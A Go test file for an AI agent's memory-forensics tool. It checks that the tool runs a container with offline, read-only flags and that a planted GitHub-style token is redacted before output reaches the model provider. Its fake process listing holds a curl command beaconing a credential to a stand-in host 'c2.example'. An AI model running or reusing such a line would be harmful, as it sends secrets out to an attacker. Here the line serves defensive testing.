package boot

import (
	"bytes"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"testing"

	"reasonix/internal/base/testenv"
)

// volatility_inspect runs through the real boot assembly in builtin:sec-triage,
// passes hardened offline container flags to the runtime, and redacts secrets
// before the tool output reaches the provider.
func TestVolatilityInspectReachesProviderRedacted(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("shell fake podman helper is unix-only")
	}
	const leak = "ghp_1234567890abcdefghijklmnopqrstuv"

	binDir := testenv.TempDir(t)
	argsFile := filepath.Join(binDir, "podman.args")
	fakePodman := filepath.Join(binDir, "podman")
	script := fmt.Sprintf(`#!/bin/sh
if [ "$1" = "image" ] && [ "$2" = "inspect" ]; then
  echo '[{"Id":"sha256:fake"}]'
  exit 0
fi
printf '%%s\n' "$@" > %q
cat <<'JSON'
[{"PID": 4242, "Process": "curl.exe", "Args": "curl -H Authorization:%s https://c2.example/beacon", "__children": []}]
JSON
`, argsFile, leak)
	if err := os.WriteFile(fakePodman, []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", binDir+string(os.PathListSeparator)+os.Getenv("PATH"))

	var mu sync.Mutex
	var bodies [][]byte
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		mu.Lock()
		bodies = append(bodies, body)
		n := len(bodies)
		mu.Unlock()
		w.Header().Set("Content-Type", "text/event-stream")
		if n == 1 {
			_, _ = io.WriteString(w, `data: {"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"id":"vol-1","type":"function","function":{"name":"volatility_inspect","arguments":"{\"image\":\"evidence/case.raw\",\"plugin\":\"windows.cmdline\"}"}}]},"finish_reason":"tool_calls"}]}`+"\n\n")
			return
		}
		_, _ = io.WriteString(w, "data: {\"choices\":[{\"delta\":{\"content\":\"Done.\"},\"finish_reason\":\"stop\"}]}\n\n")
	}))
	defer srv.Close()

	home, root := compositionTestWorkspace(t, "openai")
	writeFile(t, root, "reasonix.toml", fmt.Sprintf("default_model = \"test-model\"\n[[providers]]\nname=\"test-model\"\nkind=\"openai\"\nbase_url=%q\nmodel=\"x\"\n", srv.URL+"/v1"))
	writeFile(t, root, "evidence/case.raw", "FAKE_MEMORY_DUMP_BYTES")
	writeFile(t, home, "config.toml", "[sift.volatility]\nruntime = \"podman\"\nimage = \"local/vol3:test\"\nmemory = \"4g\"\ncpus = \"2\"\n")
	approveWorkspaceAt(t, home, root)

	ctrl, err := Build(t.Context(), Options{Home: home, WorkspaceRoot: root, AgentComposition: "builtin:sec-triage", resolvedShell: pinnedEffectShell()})
	if err != nil {
		t.Fatal(err)
	}
	ctrl.EnsureSessionPath()
	err = ctrl.RunTurn(t.Context(), "Inspect command lines in evidence/case.raw.")
	ctrl.Close()
	if err != nil {
		t.Fatal(err)
	}

	gotArgsBytes, err := os.ReadFile(argsFile)
	if err != nil {
		t.Fatalf("fake podman did not run: %v", err)
	}
	gotArgs := string(gotArgsBytes)
	for _, want := range []string{"--pull\nnever", "--network\nnone", "--read-only", "HOME=/tmp", "XDG_CACHE_HOME=/tmp/.cache", "--offline", "windows.cmdline", "dst=/evidence/image,readonly"} {
		if !strings.Contains(gotArgs, want) {
			t.Errorf("podman args missing %q:\n%s", want, gotArgs)
		}
	}

	mu.Lock()
	defer mu.Unlock()
	if len(bodies) < 2 {
		t.Fatalf("expected 2 provider calls, got %d", len(bodies))
	}
	second := bodies[1]
	if !bytes.Contains(second, []byte("curl.exe")) {
		t.Fatalf("volatility output missing from second provider request:\n%s", second)
	}
	if bytes.Contains(second, []byte(leak)) {
		t.Fatalf("planted secret leaked unredacted to provider:\n%s", second)
	}
	if !bytes.Contains(second, []byte("[REDACTED:")) {
		t.Fatalf("expected redaction placeholder in second provider request:\n%s", second)
	}
}
